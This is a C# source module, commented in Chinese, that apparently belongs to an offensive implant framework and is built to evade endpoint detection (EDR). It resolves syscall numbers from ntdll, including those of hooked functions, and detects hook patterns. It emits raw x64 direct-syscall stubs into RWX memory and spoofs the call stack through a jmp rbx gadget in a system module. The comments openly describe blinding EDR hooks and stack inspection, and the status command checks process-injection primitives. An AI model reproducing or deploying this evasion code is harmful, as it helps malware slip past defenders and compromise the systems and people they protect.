//
// 系统调用与调用栈。
//
// 背景：EDR 的用户态检测全押在 ntdll 上。它把 NtAllocateVirtualMemory /
// NtCreateThreadEx / NtWriteVirtualMemory 这些函数开头几个字节改成 jmp，
// 一跳进自己的 DLL 就能看全参数、记全调用栈。于是有两件事可以做：
//
//   ① 直接系统调用 —— 不走 ntdll 的函数体，自己按 SSN 发 syscall 指令。
//      ntdll 里的 jmp 压根不会被执行，参数和调用一次都到不了 EDR 手上。
//      代价是要知道 SSN，而 SSN 随 Windows 版本变，不能写死。
//
//   ② 栈帧伪造 —— 就算绕过了 ntdll，EDR 还有内核回调（PsSetCreateThreadNotifyRoutine
//      之类）能拿到线程的栈。这时栈上那串返回地址里，最上面一个是 ntdll 的
//      syscall 返回点（正常），再往下就是本模块的托管帧（异常：一个没签名的
//      内存页）。伪造的做法是把 rsp 临时挪到一块自己摆好的栈上，让
//      「返回地址」指向合法模块里的 jmp rbx 蹦床，真正的落点在另一块
//      分配出来的代码里。
//
// 两条路的分工要说清楚：
//   · direct  —— 绕用户态 hook，稳、安全、随时能用。日常主力。
//   · spoof   —— 骗栈回溯。它只骗「看栈」的那一类检测；把返回地址换成
//                jmp rbx 蹦床之后，较真的 EDR 会检查返回地址前一条指令是不是
//                call，蹦床不满足，照样能认出来。所以它是削弱不是隐身。
//
// SSN 的取法：读 ntdll 导出表，找到 Nt* 函数体，前 4 字节是
// `4C 8B D1 B8`（mov r10,rcx / mov eax,ssn），紧跟的 4 字节就是 SSN。
// 函数被 hook 了就取不到了，这时按地址序找最近的、没被 hook 的邻居，
// 用邻居的 SSN 加偏移量反推——ntdll 里这些桩是按 SSN 顺序排的，
// 相邻两个差 1，这个前提成立。
//
// 语言限制：csc 4.0 只到 C# 5，禁 async/await、字符串插值、nameof、表达式体成员。

using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.Runtime.InteropServices;
using System.Text;

namespace Yj
{
    public static class Spoof
    {
        // ========================================================= P/Invoke ==
        [DllImport("kernel32", SetLastError = true)]
        static extern IntPtr VirtualAlloc(IntPtr addr, UIntPtr size, uint allocType, uint protect);

        [DllImport("kernel32", SetLastError = true)]
        static extern bool VirtualFree(IntPtr addr, UIntPtr size, uint freeType);

        [DllImport("kernel32", SetLastError = true)]
        static extern bool VirtualProtect(IntPtr addr, UIntPtr size, uint newProtect, out uint old);

        [DllImport("kernel32")]
        static extern void FlushInstructionCache(IntPtr proc, IntPtr addr, UIntPtr size);

        [DllImport("kernel32")]
        static extern IntPtr GetCurrentProcess();

        // 伪造栈上那个蹦床的签名。参数是控制块指针。
        [UnmanagedFunctionPointer(CallingConvention.Winapi)]
        delegate int StubFn(IntPtr ctx);

        // 直接系统调用桩：最多 4 个参数，够覆盖绝大多数 Nt* 了。
        [UnmanagedFunctionPointer(CallingConvention.Winapi)]
        delegate int SysFn4(IntPtr a1, IntPtr a2, IntPtr a3, IntPtr a4);

        [UnmanagedFunctionPointer(CallingConvention.Winapi)]
        delegate int SysFn1(IntPtr a1);

        // ============================================================ 常量 ==
        const uint MEM_COMMIT_RESERVE = 0x3000;
        const uint PAGE_RWX = 0x40;
        const uint PAGE_RW = 0x04;
        const uint MEM_RELEASE = 0x8000;

        // 控制块布局。三处代码（构造、桩、落点）都按这张表读，改一处就得改三处。
        const int CTX_FAKE_STACK = 0x00;   // 伪造栈顶
        const int CTX_SAVED_RSP = 0x08;    // 桩写入：真实 rsp
        const int CTX_JMP_RBX = 0x10;      // 蹦床：jmp rbx
        const int CTX_PLAIN_RET = 0x18;    // rbx 指向的裸 ret
        const int CTX_ARG0 = 0x20;
        const int CTX_ARG1 = 0x28;
        const int CTX_ARG2 = 0x30;
        const int CTX_ARG3 = 0x38;
        const int CTX_SSN = 0x40;
        const int CTX_STATUS = 0x48;
        const int CTX_SIZE = 0x50;

        // ======================================================== 模块工具 ==
        static IntPtr ModuleBase(string name)
        {
            try
            {
                Process p = Process.GetCurrentProcess();
                foreach (ProcessModule m in p.Modules)
                {
                    if (string.Equals(m.ModuleName, name, StringComparison.OrdinalIgnoreCase))
                        return m.BaseAddress;
                }
            }
            catch (Exception) { }
            return IntPtr.Zero;
        }

        static long ModuleSize(string name)
        {
            try
            {
                Process p = Process.GetCurrentProcess();
                foreach (ProcessModule m in p.Modules)
                {
                    if (string.Equals(m.ModuleName, name, StringComparison.OrdinalIgnoreCase))
                        return m.ModuleMemorySize;
                }
            }
            catch (Exception) { }
            return 0;
        }

        /// <summary>取某个模块 .text 段的 [起始, 长度]。拿不到返回 false。</summary>
        static bool TextSection(IntPtr baseAddr, out long start, out long len)
        {
            start = 0; len = 0;
            if (baseAddr == IntPtr.Zero) return false;
            long b = baseAddr.ToInt64();
            int peOff = Marshal.ReadInt32((IntPtr)(b + 0x3C));
            if (peOff <= 0 || peOff > 0x1000) return false;
            int nsec = Marshal.ReadInt16((IntPtr)(b + peOff + 6));
            int optSz = Marshal.ReadInt16((IntPtr)(b + peOff + 20));
            long secTab = b + peOff + 24 + optSz;
            if (nsec <= 0 || nsec > 96) return false;

            for (int i = 0; i < nsec; i++)
            {
                long ent = secTab + i * 40;
                var nm = new byte[8];
                Marshal.Copy((IntPtr)ent, nm, 0, 8);
                string s = Encoding.ASCII.GetString(nm).TrimEnd('\0');
                if (s != ".text") continue;
                int vsize = Marshal.ReadInt32((IntPtr)(ent + 8));
                int va = Marshal.ReadInt32((IntPtr)(ent + 12));
                if (va <= 0 || vsize <= 0) return false;
                start = b + va;
                len = vsize;
                return true;
            }
            return false;
        }

        // ======================================================== SSN 解析 ==
        public class SsnInfo
        {
            public string Name;
            public long Addr;
            public int Ssn;
            public bool Hooked;
            public string HookKind;
        }

        /// <summary>
        /// 把 ntdll 里所有 Nt* 导出枚举一遍，标出哪些被 hook 了，
        /// 并给每个都算出 SSN。返回按地址升序的列表。
        /// </summary>
        public static List<SsnInfo> ResolveAll(out string note)
        {
            note = "";
            var list = new List<SsnInfo>();
            IntPtr nt = ModuleBase("ntdll.dll");
            if (nt == IntPtr.Zero) { note = "找不到 ntdll"; return list; }
            long b = nt.ToInt64();

            int peOff = Marshal.ReadInt32((IntPtr)(b + 0x3C));
            int optOff = peOff + 24;
            int magic = Marshal.ReadInt16((IntPtr)(b + optOff));
            int ddOff = optOff + (magic == 0x20B ? 112 : 96);
            int expRva = Marshal.ReadInt32((IntPtr)(b + ddOff));
            int expSize = Marshal.ReadInt32((IntPtr)(b + ddOff + 4));
            if (expRva <= 0 || expSize <= 0) { note = "ntdll 没有导出表"; return list; }

            long expDir = b + expRva;
            int nNames = Marshal.ReadInt32((IntPtr)(expDir + 0x18));
            int fnRva = Marshal.ReadInt32((IntPtr)(expDir + 0x1C));
            int nmRva = Marshal.ReadInt32((IntPtr)(expDir + 0x20));
            int orRva = Marshal.ReadInt32((IntPtr)(expDir + 0x24));
            if (nNames <= 0 || nNames > 65536) { note = "导出表项数异常: " + nNames; return list; }

            long fnTab = b + fnRva;
            long nmTab = b + nmRva;
            long orTab = b + orRva;

            for (int i = 0; i < nNames; i++)
            {
                int nameRva = Marshal.ReadInt32((IntPtr)(nmTab + i * 4));
                if (nameRva <= 0) continue;
                string nm = Marshal.PtrToStringAnsi((IntPtr)(b + nameRva));
                if (nm == null || nm.Length < 3) continue;
                if (nm[0] != 'N' || nm[1] != 't') continue;

                int ord = Marshal.ReadInt16((IntPtr)(orTab + i * 2));
                if (ord < 0 || ord > 65535) continue;
                int rva = Marshal.ReadInt32((IntPtr)(fnTab + ord * 4));
                if (rva <= 0) continue;

                var si = new SsnInfo();
                si.Name = nm;
                si.Addr = b + rva;
                si.Ssn = -1;
                si.Hooked = false;
                si.HookKind = "";

                // 函数体前 12 字节：正常桩是 4C 8B D1 B8 <ssn:4>，
                // hook 形态要看到第 12 字节（mov rax,imm64; jmp rax 那种），
                // 只读 8 字节会在下面越界。
                byte[] head = new byte[12];
                try { Marshal.Copy((IntPtr)si.Addr, head, 0, 12); }
                catch (Exception) { continue; }

                if (head[0] == 0x4C && head[1] == 0x8B && head[2] == 0xD1 && head[3] == 0xB8)
                {
                    si.Ssn = BitConverter.ToInt32(head, 4);
                }
                else if (head[0] == 0xE9)
                {
                    si.Hooked = true;
                    si.HookKind = "jmp rel32";
                }
                else if (head[0] == 0xFF && head[1] == 0x25)
                {
                    si.Hooked = true;
                    si.HookKind = "jmp [rip+disp]";
                }
                else if (head[0] == 0x48 && head[1] == 0xB8 && head[10] == 0xFF
                         && head[11] == 0xE0)
                {
                    si.Hooked = true;
                    si.HookKind = "mov rax,imm; jmp rax";
                }
                else
                {
                    si.Hooked = true;
                    si.HookKind = "未知（首字节 " + head[0].ToString("X2") + "）";
                }
                list.Add(si);
            }

            list.Sort(delegate (SsnInfo a, SsnInfo b2) { return a.Addr.CompareTo(b2.Addr); });

            // 反推被 hook 的 SSN：按地址序找最近的、SSN 已知的邻居，
            // 用「地址序下标差」当偏移量。ntdll 里这些桩是按 SSN 连续排的，
            // 中间只夹杂少量非 Nt* 的桩，所以下标差基本等于 SSN 差。
            // 为了抗夹杂，先只信紧邻的那一个，隔太远（下标差 > 0）就标记为不确定。
            int known = 0, hooked = 0;
            for (int i = 0; i < list.Count; i++)
            {
                if (!list[i].Hooked) { known++; continue; }
                hooked++;
                // 往下找
                int j = i - 1;
                while (j >= 0 && list[j].Ssn < 0) j--;
                if (j >= 0 && i - j <= 8)
                {
                    list[i].Ssn = list[j].Ssn + (i - j);
                    continue;
                }
                // 往上找
                int k = i + 1;
                while (k < list.Count && list[k].Ssn < 0) k++;
                if (k < list.Count && k - i <= 8)
                    list[i].Ssn = list[k].Ssn - (k - i);
            }
            note = "Nt* 导出 " + list.Count + " 个，干净 " + known + "，被 hook " + hooked;
            return list;
        }

        static int SsnOf(List<SsnInfo> all, string name)
        {
            foreach (SsnInfo s in all)
                if (string.Equals(s.Name, name, StringComparison.Ordinal)) return s.Ssn;
            return -1;
        }

        // ======================================================== 蹦床查找 ==
        /// <summary>
        /// 在合法模块的 .text 里找两个东西：
        ///   · FF E3   jmp rbx     —— 当伪造栈上的「返回地址」
        ///   · C3      ret         —— rbx 指过去，把控制权交给下一格
        /// 挑 kernelbase 和 ntdll 这两处，因为它们在每个进程里都必然加载。
        /// </summary>
        static bool FindGadgets(out long jmpRbx, out long plainRet, out string where)
        {
            jmpRbx = 0; plainRet = 0; where = "";
            string[] mods = new string[] { "kernelbase.dll", "kernel32.dll", "ntdll.dll" };
            foreach (string mn in mods)
            {
                IntPtr h = ModuleBase(mn);
                long st, len;
                if (!TextSection(h, out st, out len)) continue;
                if (len <= 0 || len > 64L * 1024 * 1024) continue;

                long j = 0, r = 0;
                for (long i = st; i < st + len - 2; i++)
                {
                    byte b0 = Marshal.ReadByte((IntPtr)i);
                    if (j == 0 && b0 == 0xFF && Marshal.ReadByte((IntPtr)(i + 1)) == 0xE3)
                        j = i;
                    // 裸 ret：要求前一个字节是 00 或 CC 填充，避开指令中间的 C3
                    else if (r == 0 && b0 == 0xC3)
                    {
                        byte prev = i > st ? Marshal.ReadByte((IntPtr)(i - 1)) : (byte)0;
                        if (prev == 0x00 || prev == 0xCC || prev == 0x90) r = i;
                    }
                    if (j != 0 && r != 0) break;
                }
                if (j != 0 && r != 0)
                {
                    jmpRbx = j; plainRet = r;
                    where = mn;
                    return true;
                }
            }
            return false;
        }

        // ====================================================== 桩的字节码 ==
        /// <summary>
        /// 直接系统调用桩（不带栈伪造）：
        ///   4C 8B D1        mov r10, rcx
        ///   B8 &lt;ssn&gt;       mov eax, ssn
        ///   0F 05           syscall
        ///   C3              ret
        /// 和 ntdll 里那些桩逐字节一致，只是 SSN 由我们自己填。
        /// </summary>
        static byte[] BuildDirectStub(int ssn)
        {
            var b = new List<byte>();
            b.Add(0x4C); b.Add(0x8B); b.Add(0xD1);
            b.Add(0xB8);
            b.Add((byte)(ssn & 0xFF));
            b.Add((byte)((ssn >> 8) & 0xFF));
            b.Add((byte)((ssn >> 16) & 0xFF));
            b.Add((byte)((ssn >> 24) & 0xFF));
            b.Add(0x0F); b.Add(0x05);
            b.Add(0xC3);
            return b.ToArray();
        }

        /// <summary>
        /// 带栈伪造的桩。整段指令逐条注释在下面，改之前先对着
        /// Intel 手册核一遍 modrm，错一个字节就是进程当场消失。
        ///
        ///   53                  push rbx            保存被调用者保存寄存器
        ///   57                  push rdi
        ///   48 8B C4            mov rax, rsp
        ///   48 89 41 08         mov [rcx+8], rax    把真实 rsp 存进控制块
        ///   48 8B F9            mov rdi, rcx        rdi = 控制块（整个桩里只信 rdi）
        ///   48 8B 27            mov rsp, [rdi]      rsp 切到伪造栈
        ///   48 83 EC 08         sub rsp, 8
        ///   48 B8 &lt;落点&gt;        mov rax, 落点地址
        ///   48 89 04 24         mov [rsp], rax      伪造栈第 2 格 = 落点
        ///   48 8B 47 10         mov rax, [rdi+10]   jmp rbx 蹦床
        ///   48 83 EC 08         sub rsp, 8
        ///   48 89 04 24         mov [rsp], rax      伪造栈第 1 格 = 蹦床
        ///   48 8B 5F 18         mov rbx, [rdi+18]   裸 ret
        ///   48 8B 4F 20         mov rcx, [rdi+20]   —— NT 四个参数
        ///   48 8B 57 28         mov rdx, [rdi+28]
        ///   4C 8B 47 30         mov r8,  [rdi+30]
        ///   4C 8B 4F 38         mov r9,  [rdi+38]
        ///   4C 8B D1            mov r10, rcx
        ///   8B 47 40            mov eax, [rdi+40]   SSN
        ///   0F 05               syscall
        ///   C3                  ret                 弹出蹦床 → jmp rbx → 裸 ret → 弹出落点
        ///   落点:
        ///   48 8B 67 08         mov rsp, [rdi+8]    恢复真实栈
        ///   5F                  pop rdi
        ///   5B                  pop rbx
        ///   C3                  ret                 回到托管调用方，eax 里是 NTSTATUS
        /// </summary>
        static byte[] BuildSpoofStub(long landingAddr)
        {
            var b = new List<byte>();
            b.Add(0x53);                                    // push rbx
            b.Add(0x57);                                    // push rdi
            b.AddRange(new byte[] { 0x48, 0x8B, 0xC4 });    // mov rax,rsp
            b.AddRange(new byte[] { 0x48, 0x89, 0x41, 0x08 }); // mov [rcx+8],rax
            b.AddRange(new byte[] { 0x48, 0x8B, 0xF9 });    // mov rdi,rcx
            b.AddRange(new byte[] { 0x48, 0x8B, 0x27 });    // mov rsp,[rdi]
            b.AddRange(new byte[] { 0x48, 0x83, 0xEC, 0x08 }); // sub rsp,8
            b.Add(0x48); b.Add(0xB8);                       // mov rax, imm64
            b.AddRange(BitConverter.GetBytes(landingAddr));
            b.AddRange(new byte[] { 0x48, 0x89, 0x04, 0x24 }); // mov [rsp],rax
            b.AddRange(new byte[] { 0x48, 0x8B, 0x47, 0x10 }); // mov rax,[rdi+10]
            b.AddRange(new byte[] { 0x48, 0x83, 0xEC, 0x08 }); // sub rsp,8
            b.AddRange(new byte[] { 0x48, 0x89, 0x04, 0x24 }); // mov [rsp],rax
            b.AddRange(new byte[] { 0x48, 0x8B, 0x5F, 0x18 }); // mov rbx,[rdi+18]
            b.AddRange(new byte[] { 0x48, 0x8B, 0x4F, 0x20 }); // mov rcx,[rdi+20]
            b.AddRange(new byte[] { 0x48, 0x8B, 0x57, 0x28 }); // mov rdx,[rdi+28]
            b.AddRange(new byte[] { 0x4C, 0x8B, 0x47, 0x30 }); // mov r8,[rdi+30]
            b.AddRange(new byte[] { 0x4C, 0x8B, 0x4F, 0x38 }); // mov r9,[rdi+38]
            b.AddRange(new byte[] { 0x4C, 0x8B, 0xD1 });    // mov r10,rcx
            b.AddRange(new byte[] { 0x8B, 0x47, 0x40 });    // mov eax,[rdi+40]
            b.AddRange(new byte[] { 0x0F, 0x05 });          // syscall
            b.Add(0xC3);                                    // ret
            // ---- 落点 ----
            b.AddRange(new byte[] { 0x48, 0x8B, 0x67, 0x08 }); // mov rsp,[rdi+8]
            b.Add(0x5F);                                    // pop rdi
            b.Add(0x5B);                                    // pop rbx
            b.Add(0xC3);                                    // ret
            return b.ToArray();
        }

        // ======================================================== 一次性装配 ==
        class Kit
        {
            public IntPtr Stub;
            public IntPtr Ctx;
            public IntPtr FakeStack;
            public int StubSize;
            public long JmpRbx;
            public long PlainRet;
            public string GadgetModule;
            public bool Built;
        }

        static Kit Build(List<SsnInfo> all, string target, StringBuilder log)
        {
            if (!Environment.Is64BitProcess)
            {
                log.Append("[FAIL] 32 位进程不支持：本模块的桩是 x64 字节码\n");
                return null;
            }

            long jmpRbx, plainRet;
            string where;
            if (!FindGadgets(out jmpRbx, out plainRet, out where))
            {
                log.Append("[FAIL] 在 kernelbase/kernel32/ntdll 的 .text 里没找到 jmp rbx + ret\n");
                return null;
            }
            log.Append("[OK]   蹦床 jmp rbx @ 0x").Append(jmpRbx.ToString("X"))
               .Append("（").Append(where).Append("）\n");
            log.Append("[OK]   裸 ret     @ 0x").Append(plainRet.ToString("X")).Append("\n");

            int ssn = SsnOf(all, target);
            if (ssn < 0)
            {
                log.Append("[FAIL] 解不出 ").Append(target).Append(" 的 SSN\n");
                return null;
            }

            // 桩：先按落点 0 构一遍拿到长度，落点就在最后 7 字节
            // （mov rsp,[rdi+8] 4 字节 + pop rdi + pop rbx + ret）。
            byte[] probe = BuildSpoofStub(0);
            int total = probe.Length;
            int landingOff = total - 7;

            IntPtr stub = VirtualAlloc(IntPtr.Zero, (UIntPtr)(total + 16),
                                       MEM_COMMIT_RESERVE, PAGE_RWX);
            if (stub == IntPtr.Zero)
            {
                log.Append("[FAIL] VirtualAlloc 桩失败 (err ")
                   .Append(Marshal.GetLastWin32Error()).Append(")\n");
                return null;
            }
            byte[] code = BuildSpoofStub(stub.ToInt64() + landingOff);
            Marshal.Copy(code, 0, stub, code.Length);

            // 伪造栈：64 字节够了，桩只往 rsp-8 / rsp-16 两格写。
            IntPtr fs = VirtualAlloc(IntPtr.Zero, (UIntPtr)0x100,
                                     MEM_COMMIT_RESERVE, PAGE_RW);
            if (fs == IntPtr.Zero)
            {
                log.Append("[FAIL] VirtualAlloc 伪造栈失败\n");
                return null;
            }
            long fsTop = (fs.ToInt64() + 0x100) & ~0xFL;

            IntPtr ctx = VirtualAlloc(IntPtr.Zero, (UIntPtr)CTX_SIZE,
                                      MEM_COMMIT_RESERVE, PAGE_RW);
            if (ctx == IntPtr.Zero)
            {
                log.Append("[FAIL] VirtualAlloc 控制块失败\n");
                return null;
            }
            Marshal.WriteInt64(ctx, CTX_FAKE_STACK, fsTop);
            Marshal.WriteInt64(ctx, CTX_JMP_RBX, jmpRbx);
            Marshal.WriteInt64(ctx, CTX_PLAIN_RET, plainRet);
            Marshal.WriteInt32(ctx, CTX_SSN, ssn);

            FlushInstructionCache(GetCurrentProcess(), stub, (UIntPtr)code.Length);

            var k = new Kit();
            k.Stub = stub;
            k.StubSize = total;
            k.Ctx = ctx;
            k.FakeStack = fs;
            k.JmpRbx = jmpRbx;
            k.PlainRet = plainRet;
            k.GadgetModule = where;
            k.Built = true;

            log.Append("[OK]   ").Append(target).Append(" SSN = ").Append(ssn).Append("\n");
            log.Append("[OK]   桩 @ 0x").Append(stub.ToInt64().ToString("X"))
               .Append("  ").Append(total).Append(" 字节，落点 +")
               .Append(landingOff).Append("\n");
            log.Append("[OK]   伪造栈顶 0x").Append(fsTop.ToString("X")).Append("\n");
            return k;
        }

        // ======================================================== 自检 ==
        /// <summary>
        /// 跑一次真系统调用验证桩是活的。挑 NtQuerySystemTime：
        /// 只写一个 8 字节时间戳到我们自己的缓冲区，不动任何进程/线程/
        /// 文件/注册表，失败最多是返回值非零，没有副作用。
        ///
        /// 两条路都走一遍：先 direct（稳），再 spoof（伪造栈）。
        /// spoof 若崩，说明字节码或蹦床不对，这条命令在进程里会直接消失——
        /// 所以单独用 action=spoof 时才跑，默认 selftest 只跑 direct。
        /// </summary>
        static string SelfTest(bool withSpoof)
        {
            var sb = new StringBuilder();
            string note;
            List<SsnInfo> all = ResolveAll(out note);
            sb.Append("ntdll : ").Append(note).Append("\n");
            if (all.Count == 0) return sb.ToString();

            Kit k = Build(all, "NtQuerySystemTime", sb);
            if (k == null) return sb.ToString();

            IntPtr outBuf = VirtualAlloc(IntPtr.Zero, (UIntPtr)16,
                                         MEM_COMMIT_RESERVE, PAGE_RW);
            if (outBuf == IntPtr.Zero) { sb.Append("[FAIL] 输出缓冲分配失败\n"); return sb.ToString(); }

            try
            {
                // ---- direct ----
                byte[] ds = BuildDirectStub(SsnOf(all, "NtQuerySystemTime"));
                IntPtr dstub = VirtualAlloc(IntPtr.Zero, (UIntPtr)ds.Length,
                                            MEM_COMMIT_RESERVE, PAGE_RWX);
                if (dstub == IntPtr.Zero) { sb.Append("[FAIL] direct 桩分配失败\n"); return sb.ToString(); }
                try
                {
                    Marshal.Copy(ds, 0, dstub, ds.Length);
                    FlushInstructionCache(GetCurrentProcess(), dstub, (UIntPtr)ds.Length);
                    var f = (SysFn1)Marshal.GetDelegateForFunctionPointer(dstub, typeof(SysFn1));
                    Marshal.WriteInt64(outBuf, 0L);
                    int st = f(outBuf);
                    long t = Marshal.ReadInt64(outBuf);
                    sb.Append("direct : NTSTATUS=0x").Append(st.ToString("X"))
                      .Append("  time=").Append(t);
                    if (t > 0)
                    {
                        try
                        {
                            sb.Append("  → ")
                              .Append(DateTime.FromFileTimeUtc(t).ToLocalTime()
                                      .ToString("yyyy-MM-dd HH:mm:ss"));
                        }
                        catch (Exception) { }
                        sb.Append("  可用\n");
                    }
                    else sb.Append("  ← 时间戳为 0，桩没跑对\n");
                }
                finally { VirtualFree(dstub, UIntPtr.Zero, MEM_RELEASE); }

                // ---- spoof ----
                if (withSpoof)
                {
                    sb.Append("spoof  : 即将用伪造栈发同一句 syscall。\n");
                    sb.Append("         这一步要是崩了，本进程会直接消失、不留日志。\n");
                    Marshal.WriteInt64(k.Ctx, CTX_ARG0, outBuf.ToInt64());
                    Marshal.WriteInt64(k.Ctx, CTX_ARG1, 0);
                    Marshal.WriteInt64(k.Ctx, CTX_ARG2, 0);
                    Marshal.WriteInt64(k.Ctx, CTX_ARG3, 0);
                    Marshal.WriteInt64(outBuf, 0L);

                    var sf = (StubFn)Marshal.GetDelegateForFunctionPointer(k.Stub, typeof(StubFn));
                    int st2 = sf(k.Ctx);
                    long t2 = Marshal.ReadInt64(outBuf);
                    sb.Append("         返回 NTSTATUS=0x").Append(st2.ToString("X"))
                      .Append("  time=").Append(t2);
                    sb.Append(t2 > 0 ? "  伪造栈可用\n" : "  ← 时间戳为 0\n");
                }
                else
                {
                    sb.Append("spoof  : 已装配未执行（action=spoof 才会真跑）\n");
                }
            }
            finally { VirtualFree(outBuf, UIntPtr.Zero, MEM_RELEASE); }
            return sb.ToString();
        }

        // ======================================================== 对外命令 ==
        /// <summary>
        /// syscall [action=status|ssn|selftest|spoof] [name=NtXxx]
        ///
        ///   status   看看 ntdll 被 hook 成什么样了，有几个桩还能读
        ///   ssn      列出所有 Nt* 的 SSN（被 hook 的标出来）
        ///   selftest 装配桩 + 走 direct 路径发一次 NtQuerySystemTime
        ///   spoof    同上，再加一步伪造栈调用（有崩的可能，单独开关）
        /// </summary>
        public static void Cmd(Dictionary<string, object> args, Executor.EmitFn emit)
        {
            string a = S(args, "action", "status").ToLowerInvariant();
            var sb = new StringBuilder();

            string note;
            List<SsnInfo> all = ResolveAll(out note);

            if (a == "status")
            {
                sb.Append("===== 系统调用 =====\n");
                sb.Append("位宽   : ").Append(Environment.Is64BitProcess ? "64" : "32");
                if (!Environment.Is64BitProcess)
                    sb.Append("（32 位下本模块不可用，桩是 x64 字节码）");
                sb.Append("\n");
                sb.Append("ntdll  : ").Append(note).Append("\n");

                int hooked = 0;
                var names = new List<string>();
                foreach (SsnInfo s in all)
                {
                    if (!s.Hooked) continue;
                    hooked++;
                    if (names.Count < 24) names.Add(s.Name + "(" + s.HookKind + ")");
                }
                if (hooked == 0)
                    sb.Append("hook   : 没有，ntdll 是干净的（没有 EDR 或已被 unhook）\n");
                else
                {
                    sb.Append("hook   : ").Append(hooked).Append(" 个 Nt* 被改过\n");
                    foreach (string n in names) sb.Append("         ").Append(n).Append("\n");
                    if (hooked > names.Count)
                        sb.Append("         …… 还有 ").Append(hooked - names.Count).Append(" 个\n");
                }

                long jr, pr; string wh;
                sb.Append("蹦床   : ");
                if (FindGadgets(out jr, out pr, out wh))
                    sb.Append("jmp rbx @ 0x").Append(jr.ToString("X"))
                      .Append("，ret @ 0x").Append(pr.ToString("X"))
                      .Append("（").Append(wh).Append("）\n");
                else sb.Append("没找到，伪造栈不可用\n");

                foreach (string probe in new string[] { "NtQuerySystemTime",
                                                       "NtAllocateVirtualMemory",
                                                       "NtProtectVirtualMemory",
                                                       "NtCreateThreadEx",
                                                       "NtWriteVirtualMemory",
                                                       "NtReadVirtualMemory" })
                {
                    int s2 = SsnOf(all, probe);
                    sb.Append("  ").Append(probe.PadRight(26))
                      .Append(s2 >= 0 ? "SSN " + s2 : "SSN 未知").Append("\n");
                }
                W(emit, sb.ToString());
                return;
            }

            if (a == "ssn")
            {
                string filter = S(args, "name", "");
                sb.Append("===== Nt* SSN =====\n");
                int shown = 0;
                foreach (SsnInfo s in all)
                {
                    if (filter.Length > 0
                        && s.Name.IndexOf(filter, StringComparison.OrdinalIgnoreCase) < 0) continue;
                    sb.Append(s.Ssn >= 0 ? s.Ssn.ToString().PadLeft(4) : "   ?")
                      .Append("  ").Append(s.Name);
                    if (s.Hooked) sb.Append("   [hook: ").Append(s.HookKind).Append("]");
                    sb.Append("\n");
                    shown++;
                    if (shown > 600) { sb.Append("…… 截断\n"); break; }
                }
                sb.Append("\n共 ").Append(shown).Append(" 条\n");
                W(emit, sb.ToString());
                return;
            }

            if (a == "selftest" || a == "spoof")
            {
                sb.Append("===== 桩自检 =====\n");
                sb.Append(SelfTest(a == "spoof"));
                W(emit, sb.ToString());
                return;
            }

            sb.Append("[FAIL] action 只接受 status / ssn / selftest / spoof\n");
            W(emit, sb.ToString());
        }

        static string S(Dictionary<string, object> a, string k, string dflt)
        {
            object v;
            if (a != null && a.TryGetValue(k, out v) && v != null) return v.ToString();
            return dflt;
        }

        static void W(Executor.EmitFn emit, string s)
        {
            emit(Encoding.UTF8.GetBytes(s), true, 0);
        }
    }
}
